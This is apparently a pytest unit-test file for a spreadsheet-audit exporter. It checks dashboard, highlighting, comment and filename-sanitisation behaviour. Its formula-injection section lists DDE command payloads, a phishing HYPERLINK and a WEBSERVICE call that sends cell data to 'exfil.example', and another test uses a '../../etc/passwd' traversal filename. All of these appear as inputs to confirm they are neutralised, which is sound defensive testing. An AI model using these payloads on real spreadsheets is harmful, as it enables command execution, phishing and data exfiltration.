"""Unit tests for `excel_exporter` (feature 003, US2, T019). No database, no network.

The workbooks are built from spreadsheets audited by the real engine, so every finding sits
where the engine put it: `row_index` is the 1-based data row (worksheet row `row_index + 1`).
The reference ledger (`sample_data/demo_ledger_anomalies.csv`, 63 x 7) yields a CRITICAL
formula at row 61 (`description`), a HIGH Benford violation on `amount`, HIGH IQR and modified-Z
outliers at rows 55 and 56 (`amount`), a HIGH partial duplicate at row 63, a MEDIUM exact
duplicate at row 62, and LOW missing cells at rows 58-60.
"""

import csv
import dataclasses
import io
import uuid
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import pytest
from openpyxl import Workbook, load_workbook
from openpyxl.worksheet.worksheet import Worksheet

from app.models.anomaly import AnomalySeverity, AnomalyType
from app.models.audit_job import AuditFileFormat, AuditRowIndexBasis
from app.services import excel_exporter, statistical_engine
from app.services.excel_exporter import (
    COMMENT_AUTHOR,
    DASHBOARD_SHEET,
    DATA_SHEET,
    FINDINGS_HEADERS,
    FINDINGS_SHEET,
    SEVERITY_STYLES,
    ExportContext,
    build_highlighted_audit_workbook,
    sanitize_export_filename,
)
from app.services.executive_report_service import (
    ReportContext,
    ReportFinding,
    build_deterministic_fallback_report,
    compute_financial_exposure,
)
from app.services.statistical_engine import audit_spreadsheet

LEDGER = Path(__file__).resolve().parents[3] / "sample_data" / "demo_ledger_anomalies.csv"
JOB_ID = uuid.UUID("3b0c1a2e-9d8f-4e7a-8b6c-5d4e3f2a1b0c")
COMPLETED_AT = datetime(2026, 11, 6, 12, 30, tzinfo=UTC)
GENERATED_AT = datetime(2026, 11, 6, 12, 45, tzinfo=UTC)
SHEETS = [DASHBOARD_SHEET, DATA_SHEET, FINDINGS_SHEET]
FILLS = {
    "CRITICAL": ("FEE2E2", "DC2626"),
    "HIGH": ("FFEDD5", "EA580C"),
    "MEDIUM": ("FEF9C3", "CA8A04"),
    "LOW": ("E0F2FE", "0284C7"),
}
# Columns of the reference ledger.
AMOUNT, DESCRIPTION, COST_CENTER = "F", "G", "E"


# --- Builders ----------------------------------------------------------------------------------


def export_context(
    content: bytes,
    file_format: AuditFileFormat = "CSV",
    *,
    filename: str = "ledger.csv",
    key_columns: list[str] | None = None,
) -> ExportContext:
    """An export context for `content` as audited by the real engine, with the fallback report."""
    outcome = audit_spreadsheet(
        content, file_format, max_rows=100_000, is_demo=False, key_columns=key_columns
    )
    findings = [ReportFinding(**dataclasses.asdict(found)) for found in outcome.anomalies]
    report_context = ReportContext(
        job_id=JOB_ID,
        filename=filename,
        row_count=outcome.row_count,
        column_count=outcome.column_count,
        summary=outcome.metadata_summary,
        findings=findings,
    )
    report = build_deterministic_fallback_report(
        report_context,
        compute_financial_exposure(outcome.metadata_summary, findings),
        generated_at=GENERATED_AT,
    )
    return ExportContext(
        job_id=JOB_ID,
        filename=filename,
        file_format=file_format,
        row_count=outcome.row_count,
        column_count=outcome.column_count,
        completed_at=COMPLETED_AT,
        summary=outcome.metadata_summary,
        findings=findings,
        row_index_basis="DATA_ROW",
        executive_report=report,
    )


def workbook_of(source: bytes | None, context: ExportContext) -> Workbook:
    return load_workbook(io.BytesIO(build_highlighted_audit_workbook(source, context)))


def export(content: bytes, file_format: AuditFileFormat = "CSV", **kwargs: Any) -> Workbook:
    return workbook_of(content, export_context(content, file_format, **kwargs))


def ledger_rows() -> list[list[str]]:
    return list(csv.reader(io.StringIO(LEDGER.read_text(encoding="utf-8"))))


def csv_bytes(rows: list[list[str]], delimiter: str = ",") -> bytes:
    buffer = io.StringIO()
    csv.writer(buffer, delimiter=delimiter, lineterminator="\n").writerows(rows)
    return buffer.getvalue().encode("utf-8")


def xlsx_bytes(rows: list[list[Any]]) -> bytes:
    workbook = Workbook()
    sheet = workbook.active
    assert sheet is not None
    sheet.title = "Ledger"
    for row in rows:
        sheet.append(row)
    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def ledger_as_xlsx() -> bytes:
    """The reference ledger as a workbook: numbers as numbers, the formula as a formula."""
    rows: list[list[Any]] = []
    for position, row in enumerate(ledger_rows()):
        if position == 0:
            rows.append(list(row))
            continue
        amount = float(row[5]) if row[5] else None
        rows.append([*(cell or None for cell in row[:5]), amount, row[6] or None])
    return xlsx_bytes(rows)


def fill_of(cell: Any) -> str:
    return str(cell.fill.fgColor.rgb)[-6:]


def border_of(cell: Any) -> str:
    return str(cell.border.left.color.rgb)[-6:] if cell.border.left.color is not None else ""


def find_row(sheet: Worksheet, text: str, column: int = 1) -> int:
    for row in range(1, sheet.max_row + 1):
        if sheet.cell(row=row, column=column).value == text:
            return row
    raise AssertionError(f"{text!r} not found in column {column} of {sheet.title}")


def table_below(sheet: Worksheet, title: str, width: int) -> list[list[Any]]:
    """The rows under a dashboard table's title and header row, up to the next blank row."""
    row = find_row(sheet, title) + 2
    rows = []
    while sheet.cell(row=row, column=1).value not in (None, ""):
        rows.append([sheet.cell(row=row, column=c).value for c in range(1, width + 1)])
        row += 1
    return rows


def every_cell(workbook: Workbook) -> list[Any]:
    return [cell for sheet in workbook.worksheets for row in sheet.iter_rows() for cell in row]


def finding(
    anomaly_type: AnomalyType,
    severity: AnomalySeverity,
    row_index: int | None,
    column_name: str | None,
    observed_value: str = "x",
) -> ReportFinding:
    return ReportFinding(
        anomaly_type=anomaly_type,
        severity=severity,
        row_index=row_index,
        column_name=column_name,
        observed_value=observed_value,
        expected_or_threshold="threshold",
        details=None,
    )


SMALL_CSV = b"vendor,amount,memo\nAcme,100.00,ok\nBeta,250.00,ok\nGamma,300.00,ok\n"


# --- (1) Three sheets for CSV (any delimiter) and XLSX sources --------------------------------


@pytest.mark.parametrize("delimiter", [",", ";", "\t"])
def test_a_csv_export_has_the_three_sheets_in_order(delimiter: str) -> None:
    workbook = export(csv_bytes(ledger_rows(), delimiter))

    assert workbook.sheetnames == SHEETS


@pytest.mark.parametrize("delimiter", [",", ";", "\t"])
def test_the_data_sheet_holds_the_whole_csv_grid(delimiter: str) -> None:
    rows = ledger_rows()

    sheet = export(csv_bytes(rows, delimiter))[DATA_SHEET]

    assert [cell.value for cell in sheet[1]] == rows[0]
    assert sheet.max_row == len(rows)
    assert sheet["A2"].value == "INV-2026-0001"
    assert sheet[f"{AMOUNT}2"].value == pytest.approx(1245.80)
    assert sheet["A64"].value == rows[63][0]


def test_an_xlsx_export_has_the_three_sheets_and_the_grid() -> None:
    workbook = export(ledger_as_xlsx(), "XLSX", filename="ledger.xlsx")

    assert workbook.sheetnames == SHEETS
    sheet = workbook[DATA_SHEET]
    assert sheet.max_row == 64
    assert sheet["A2"].value == "INV-2026-0001"
    assert sheet[f"{AMOUNT}56"].value == pytest.approx(187450.0)


# --- (2) The KPI dashboard ---------------------------------------------------------------------


def test_the_dashboard_lists_the_audit_metadata() -> None:
    sheet = export(LEDGER.read_bytes())[DASHBOARD_SHEET]

    def value(label: str) -> Any:
        return sheet.cell(row=find_row(sheet, label), column=2).value

    assert value("Filename") == "ledger.csv"
    assert value("Job ID") == str(JOB_ID)
    assert value("Source Format") == "CSV"
    assert value("Total Rows") == 63
    assert value("Total Columns") == 7
    assert value("Total Detected Anomalies") == 12
    assert value("Completed At UTC") == "2026-11-06 12:30:00 UTC"
    assert fill_of(sheet["A1"]) == "0F172A"


def test_the_dashboard_has_the_severity_breakdown_with_color_badges() -> None:
    sheet = export(LEDGER.read_bytes())[DASHBOARD_SHEET]

    rows = table_below(sheet, "Severity Breakdown", 2)

    assert rows == [["CRITICAL", 1], ["HIGH", 6], ["MEDIUM", 1], ["LOW", 4]]
    first = find_row(sheet, "Severity Breakdown") + 2
    for offset, severity in enumerate(("CRITICAL", "HIGH", "MEDIUM", "LOW")):
        assert fill_of(sheet.cell(row=first + offset, column=1)) == FILLS[severity][0]


def test_the_dashboard_counts_every_anomaly_class() -> None:
    sheet = export(LEDGER.read_bytes())[DASHBOARD_SHEET]

    rows = dict(table_below(sheet, "Anomalies by Class", 2))

    assert rows == {
        "FORMULA_INJECTION": 1,
        "DUPLICATE_EXACT": 1,
        "DUPLICATE_PARTIAL": 1,
        "BENFORD_VIOLATION": 1,
        "OUTLIER_IQR": 2,
        "OUTLIER_MODIFIED_ZSCORE": 2,
        "MISSING_VALUE": 4,
    }


def test_the_dashboard_has_the_benford_analysis_per_numeric_column() -> None:
    sheet = export(LEDGER.read_bytes())[DASHBOARD_SHEET]

    [row] = table_below(sheet, "Benford's Law Analysis", 7)

    column, eligible, sample_size, chi_square, p_value, critical_value, status = row
    assert (column, eligible, status) == ("amount", "Yes", "VIOLATION")
    assert sample_size == 62  # the -125.50 credit memo is not a positive value
    assert chi_square == pytest.approx(42.5993, abs=1e-4)
    assert p_value == pytest.approx(1.045e-06, rel=1e-3)
    assert critical_value == pytest.approx(15.507, abs=1e-3)


def test_the_dashboard_carries_the_executive_summary_and_remediation_plan() -> None:
    context = export_context(LEDGER.read_bytes())
    sheet = workbook_of(LEDGER.read_bytes(), context)[DASHBOARD_SHEET]
    report = context.executive_report

    summary_row = find_row(sheet, "Executive Summary")
    assert sheet.cell(row=summary_row + 1, column=1).value == report.executive_summary
    exposure_row = find_row(sheet, "Financial Exposure")
    assert sheet.cell(row=exposure_row, column=2).value == pytest.approx(
        report.total_calculated_financial_exposure
    )
    assert sheet.cell(row=exposure_row, column=3).value == report.exposure_currency
    actions = table_below(sheet, "Priority Remediation Actions", 3)
    assert actions == [
        [action.priority, action.control_area, action.action]
        for action in report.priority_remediation_actions
    ]


def test_a_model_written_report_is_credited_on_the_dashboard() -> None:
    context = export_context(LEDGER.read_bytes())
    report = context.executive_report.model_copy(
        update={"model_name": "gemini-2.5-flash", "is_fallback": False}
    )

    sheet = workbook_of(LEDGER.read_bytes(), dataclasses.replace(context, executive_report=report))[
        DASHBOARD_SHEET
    ]

    assert sheet.cell(row=find_row(sheet, "Report Source"), column=2).value == "gemini-2.5-flash"


# --- (3) Severity fills and borders, highest severity first ------------------------------------


def test_cell_findings_get_their_severity_fill_and_border() -> None:
    sheet = export(LEDGER.read_bytes())[DATA_SHEET]

    formula = sheet[f"{DESCRIPTION}62"]  # data row 61
    outlier = sheet[f"{AMOUNT}56"]  # data row 55
    missing = sheet[f"{COST_CENTER}59"]  # data row 58
    assert (fill_of(formula), border_of(formula)) == FILLS["CRITICAL"]
    assert (fill_of(outlier), border_of(outlier)) == FILLS["HIGH"]
    assert (fill_of(missing), border_of(missing)) == FILLS["LOW"]


def test_clean_cells_are_not_highlighted() -> None:
    sheet = export(LEDGER.read_bytes())[DATA_SHEET]

    assert sheet["A2"].fill.fill_type is None
    assert sheet["A2"].comment is None


def test_row_findings_highlight_every_cell_of_the_row() -> None:
    sheet = export(LEDGER.read_bytes())[DATA_SHEET]

    exact = [sheet.cell(row=63, column=c) for c in range(1, 8)]  # data row 62, MEDIUM
    partial = [sheet.cell(row=64, column=c) for c in range(1, 8)]  # data row 63, HIGH
    assert {fill_of(cell) for cell in exact} == {FILLS["MEDIUM"][0]}
    assert {fill_of(cell) for cell in partial} == {FILLS["HIGH"][0]}


def test_the_highest_severity_wins_on_a_cell_hit_more_than_once() -> None:
    context = export_context(SMALL_CSV)
    findings = [
        finding("MISSING_VALUE", "LOW", 2, "amount"),
        finding("OUTLIER_IQR", "HIGH", 2, "amount"),
        finding("OUTLIER_MODIFIED_ZSCORE", "MEDIUM", 2, "amount"),
    ]

    sheet = workbook_of(SMALL_CSV, dataclasses.replace(context, findings=findings))[DATA_SHEET]

    assert (fill_of(sheet["B3"]), border_of(sheet["B3"])) == FILLS["HIGH"]


def spaced_csv() -> bytes:
    """Header on row 2 and data on rows 3, 6 and 7, as a spreadsheet numbers them."""
    return b"\nvendor,amount,memo\nAcme,100.00,ok\n\n\nBeta,250.00,ok\nGamma,300.00,ok\n"


def spaced_xlsx() -> bytes:
    """The same sheet. Its file has no `<row>` at all for the rows left blank."""
    workbook = Workbook()
    sheet = workbook.active
    assert sheet is not None
    grid = {
        2: ("vendor", "amount", "memo"),
        3: ("Acme", 100.0, "ok"),
        6: ("Beta", 250.0, "ok"),
        7: ("Gamma", 300.0, "ok"),
    }
    for number, values in grid.items():
        for column, value in enumerate(values, start=1):
            sheet.cell(row=number, column=column, value=value)
    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


@pytest.mark.parametrize(("basis", "beta", "gamma"), [("DATA_ROW", 2, 3), ("PHYSICAL", 6, 7)])
@pytest.mark.parametrize(
    ("content", "file_format"),
    [(spaced_csv(), "CSV"), (spaced_xlsx(), "XLSX")],
    ids=["csv", "xlsx"],
)
def test_findings_are_placed_by_the_row_numbering_of_their_job(
    content: bytes, file_format: AuditFileFormat, basis: AuditRowIndexBasis, beta: int, gamma: int
) -> None:
    # The grid leaves the blank rows out: Acme, Beta and Gamma are on its rows 2, 3 and 4.
    context = dataclasses.replace(
        export_context(content, file_format),
        row_index_basis=basis,
        findings=[
            finding("OUTLIER_IQR", "HIGH", beta, "amount"),
            finding("DUPLICATE_EXACT", "MEDIUM", gamma, None),
        ],
    )

    sheet = workbook_of(content, context)[DATA_SHEET]

    assert [cell.value for cell in sheet["A"]] == ["vendor", "Acme", "Beta", "Gamma"]
    highlighted = {
        cell.coordinate: fill_of(cell)
        for row in sheet.iter_rows(min_row=2)
        for cell in row
        if cell.fill.fill_type is not None
    }
    medium = FILLS["MEDIUM"][0]
    assert highlighted == {"B3": FILLS["HIGH"][0], "A4": medium, "B4": medium, "C4": medium}


def test_a_cell_finding_above_a_row_finding_keeps_its_own_severity() -> None:
    context = export_context(SMALL_CSV)
    findings = [
        finding("FORMULA_INJECTION", "CRITICAL", 1, "memo"),
        finding("DUPLICATE_EXACT", "MEDIUM", 1, None),
        finding("MISSING_VALUE", "LOW", 1, "vendor"),
    ]

    sheet = workbook_of(SMALL_CSV, dataclasses.replace(context, findings=findings))[DATA_SHEET]

    assert fill_of(sheet["C2"]) == FILLS["CRITICAL"][0]  # its own finding outranks the row
    assert fill_of(sheet["B2"]) == FILLS["MEDIUM"][0]  # only the row's finding
    assert fill_of(sheet["A2"]) == FILLS["MEDIUM"][0]  # the row's MEDIUM outranks its LOW


def test_the_severity_styles_are_the_ruled_palette() -> None:
    assert {severity: tuple(style) for severity, style in SEVERITY_STYLES.items()} == FILLS


# --- (4) Aggregated comments -------------------------------------------------------------------


def test_a_cell_hit_by_two_tests_carries_both_in_one_comment() -> None:
    comment = export(LEDGER.read_bytes())[DATA_SHEET][f"{AMOUNT}56"].comment

    assert comment is not None
    assert comment.author == COMMENT_AUTHOR
    text = comment.text
    assert "OUTLIER_IQR" in text and "OUTLIER_MODIFIED_ZSCORE" in text
    assert text.index("OUTLIER_IQR") < text.index("OUTLIER_MODIFIED_ZSCORE")
    assert "187450.00" in text and "Within [-2367.2, 9406.32]" in text


def test_aggregated_comments_list_findings_by_severity() -> None:
    context = export_context(SMALL_CSV)
    findings = [
        finding("MISSING_VALUE", "LOW", 2, "amount"),
        finding("OUTLIER_IQR", "HIGH", 2, "amount"),
    ]

    comment = workbook_of(SMALL_CSV, dataclasses.replace(context, findings=findings))[DATA_SHEET][
        "B3"
    ].comment

    assert comment is not None
    assert comment.text.index("OUTLIER_IQR") < comment.text.index("MISSING_VALUE")


@pytest.mark.parametrize(
    ("worksheet_row", "anomaly_type"), [(63, "DUPLICATE_EXACT"), (64, "DUPLICATE_PARTIAL")]
)
def test_row_findings_are_annotated_on_the_rows_first_cell(
    worksheet_row: int, anomaly_type: str
) -> None:
    comment = export(LEDGER.read_bytes())[DATA_SHEET].cell(row=worksheet_row, column=1).comment

    assert comment is not None
    assert anomaly_type in comment.text


def test_a_benford_violation_is_annotated_on_its_header() -> None:
    header = export(LEDGER.read_bytes())[DATA_SHEET][f"{AMOUNT}1"]

    assert header.value == "amount"
    assert header.comment is not None
    assert "BENFORD_VIOLATION" in header.comment.text
    assert "chi_square=42.5993" in header.comment.text
    assert border_of(header) == FILLS["HIGH"][1]


def test_headers_are_dark_slate_with_white_bold_text() -> None:
    header = export(LEDGER.read_bytes())[DATA_SHEET]["A1"]

    assert fill_of(header) == "1E293B"
    assert header.font.bold
    assert str(header.font.color.rgb)[-6:] == "FFFFFF"


# --- (5) Formula injection neutralization ------------------------------------------------------

PAYLOADS = [
    "=cmd|' /C calc'!A0",
    '=HYPERLINK("http://vendor-payments.example/update","Update bank details")',
    '=WEBSERVICE("http://exfil.example/?d="&A1)',
    "+cmd|' /C notepad'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
]


def payload_csv() -> bytes:
    rows = [["vendor", "amount", "memo"], ["Acme", "-125.50", "ok"]]
    rows += [[f"V{index}", f"{100 + index}.00", payload] for index, payload in enumerate(PAYLOADS)]
    return csv_bytes(rows)


@pytest.mark.parametrize("position", range(len(PAYLOADS)))
def test_csv_formula_payloads_are_written_as_quoted_text(position: int) -> None:
    sheet = export(payload_csv())[DATA_SHEET]

    cell = sheet.cell(row=3 + position, column=3)
    assert cell.value == "'" + PAYLOADS[position]
    assert cell.data_type == "s"
    assert (fill_of(cell), border_of(cell)) == FILLS["CRITICAL"]


def test_signed_numbers_are_not_neutralized() -> None:
    cell = export(payload_csv())[DATA_SHEET]["B2"]

    assert cell.value == pytest.approx(-125.50)
    assert cell.data_type == "n"


def test_the_findings_log_quotes_formula_payloads_too() -> None:
    workbook = export(payload_csv())
    log = workbook[FINDINGS_SHEET]

    observed = FINDINGS_HEADERS.index("Observed Value") + 1
    kinds = FINDINGS_HEADERS.index("Anomaly Type") + 1
    payload_cells = [
        log.cell(row=row, column=observed)
        for row in range(2, log.max_row + 1)
        if log.cell(row=row, column=kinds).value == "FORMULA_INJECTION"
    ]
    assert len(payload_cells) == len(PAYLOADS)
    for cell in payload_cells:
        assert str(cell.value).startswith("'")
        assert cell.data_type == "s"


def test_no_cell_of_the_export_is_a_formula() -> None:
    workbook = export(payload_csv())

    assert [cell.coordinate for cell in every_cell(workbook) if cell.data_type == "f"] == []


def test_a_formula_header_is_written_as_quoted_text() -> None:
    content = b"=cmd|' /C calc'!A0,amount\nAcme,100\nBeta,200\n"

    header = export(content)[DATA_SHEET]["A1"]

    assert header.value == "'=cmd|' /C calc'!A0"
    assert header.data_type == "s"


def test_dangerous_xlsx_formulas_are_neutralized_and_scalars_kept() -> None:
    rows: list[list[Any]] = [
        ["vendor", "amount", "link"],
        ["Acme", -125.5, '=HYPERLINK("http://vendor-payments.example/update","Update")'],
        ["Beta", 42.5, '=WEBSERVICE("http://exfil.example/")'],
        ["Gamma", 310.0, "plain text"],
        ["Delta", 99.0, "=SUM(B2:B3)"],  # benign, but without a cached value
    ]

    workbook = export(xlsx_bytes(rows), "XLSX", filename="links.xlsx")
    sheet = workbook[DATA_SHEET]

    assert sheet["C2"].value == "'" + rows[1][2]
    assert sheet["C3"].value == "'" + rows[2][2]
    assert (sheet["C2"].data_type, sheet["C3"].data_type) == ("s", "s")
    assert (sheet["B2"].value, sheet["B3"].value, sheet["C4"].value) == (-125.5, 42.5, "plain text")
    assert [cell.coordinate for cell in every_cell(workbook) if cell.data_type == "f"] == []


def test_illegal_control_characters_are_dropped() -> None:
    content = b"vendor,amount\nAc\x0bme,100\nBe\x0cta,200\nGamma,300\n"

    sheet = export(content)[DATA_SHEET]

    assert (sheet["A2"].value, sheet["A3"].value) == ("Acme", "Beta")


# --- (6) The findings log ----------------------------------------------------------------------


def test_the_findings_log_lists_every_persisted_finding_in_rank_order() -> None:
    context = export_context(LEDGER.read_bytes())
    log = workbook_of(LEDGER.read_bytes(), context)[FINDINGS_SHEET]

    assert [cell.value for cell in log[1]] == list(FINDINGS_HEADERS)
    assert FINDINGS_HEADERS == (
        "Rank",
        "Severity",
        "Anomaly Type",
        "Row Index",
        "Column Name",
        "Observed Value",
        "Expected / Threshold",
    )
    rows = [[cell.value for cell in row] for row in log.iter_rows(min_row=2)]
    assert rows == [
        [
            rank,
            found.severity,
            found.anomaly_type,
            found.row_index,
            found.column_name,
            found.observed_value,
            found.expected_or_threshold,
        ]
        for rank, found in enumerate(context.findings, start=1)
    ]


def test_the_findings_log_has_a_frozen_header_and_an_auto_filter() -> None:
    log = export(LEDGER.read_bytes())[FINDINGS_SHEET]

    assert log.freeze_panes == "A2"
    assert log.auto_filter.ref == "A1:G13"


def test_the_data_sheet_freezes_its_header_row() -> None:
    assert export(LEDGER.read_bytes())[DATA_SHEET].freeze_panes == "A2"


def test_the_findings_log_colors_each_severity() -> None:
    log = export(LEDGER.read_bytes())[FINDINGS_SHEET]

    assert (log["B2"].value, fill_of(log["B2"])) == ("CRITICAL", FILLS["CRITICAL"][0])


# --- Source availability and file names --------------------------------------------------------


def test_without_the_source_file_the_workbook_still_has_three_sheets() -> None:
    context = export_context(LEDGER.read_bytes())

    workbook = workbook_of(None, context)

    assert workbook.sheetnames == SHEETS
    sheet = workbook[DATA_SHEET]
    assert [cell.value for cell in sheet[1]] == context.summary.sanitized_headers
    assert "no longer available" in str(sheet["A2"].value)
    assert workbook[FINDINGS_SHEET].max_row == len(context.findings) + 1


@pytest.mark.parametrize(
    ("filename", "expected"),
    [
        (
            "Q3_2026_Accounts_Payable_Ledger.xlsx",
            "Q3_2026_Accounts_Payable_Ledger_audit_report.xlsx",
        ),
        ("ledger.csv", "ledger_audit_report.xlsx"),
        ('my "ledger"; v2.csv', "my_ledger_v2_audit_report.xlsx"),
        ("relatório final.xlsx", "relatorio_final_audit_report.xlsx"),
        ("../../etc/passwd.csv", "passwd_audit_report.xlsx"),
        (".csv", "spreadsheet_audit_report.xlsx"),
        ("", "spreadsheet_audit_report.xlsx"),
    ],
)
def test_the_export_filename_is_a_safe_ascii_stem(filename: str, expected: str) -> None:
    assert sanitize_export_filename(filename) == expected


def test_a_long_filename_stem_is_shortened() -> None:
    name = sanitize_export_filename("a" * 300 + ".csv")

    assert name.endswith("_audit_report.xlsx")
    assert len(name) <= 150


# --- Phase 4 review fixes ----------------------------------------------------------------------


def test_excel_error_literals_stay_text_on_clean_rows() -> None:
    content = b"vendor,ratio\nAcme,#N/A\nBeta,#DIV/0!\nGamma,0.5\n"

    sheet = export(content)[DATA_SHEET]

    assert (sheet["B2"].value, sheet["B2"].data_type) == ("#N/A", "s")
    assert (sheet["B3"].value, sheet["B3"].data_type) == ("#DIV/0!", "s")


def test_long_csv_integers_stay_text_so_excel_shows_every_digit() -> None:
    content = b"vendor,account\nAcme,123456789012\nBeta,12345678901\nGamma,42\n"

    sheet = export(content)[DATA_SHEET]

    assert sheet["B2"].value == "123456789012"
    assert sheet["B3"].value == 12345678901


def test_the_source_is_re_read_within_the_tier_caps(monkeypatch: pytest.MonkeyPatch) -> None:
    # The audit already enforced these caps; reading with Excel's own limits instead would turn
    # off the engine's trimming of padded XLSX rows.
    seen: dict[str, Any] = {}
    real_loader = statistical_engine._load_csv

    def recording_loader(content: bytes, **kwargs: Any) -> Any:
        seen.update(kwargs)
        return real_loader(content, **kwargs)

    monkeypatch.setattr(excel_exporter, "_load_csv", recording_loader)
    context = dataclasses.replace(export_context(SMALL_CSV), max_rows=500, max_columns=12)

    workbook_of(SMALL_CSV, context)

    assert (seen["max_rows"], seen["max_columns"]) == (500, 12)


def test_an_excel_error_is_noted_on_its_cell_and_stays_text() -> None:
    sheet = export(b"vendor,amount\nAcme,10\nBeta,#DIV/0!\nGamma,30\n")[DATA_SHEET]

    assert (sheet["B3"].value, sheet["B3"].data_type) == ("#DIV/0!", "s")
    assert sheet["B3"].comment is not None
    assert "[LOW] MISSING_VALUE\nObserved: #DIV/0!" in sheet["B3"].comment.text
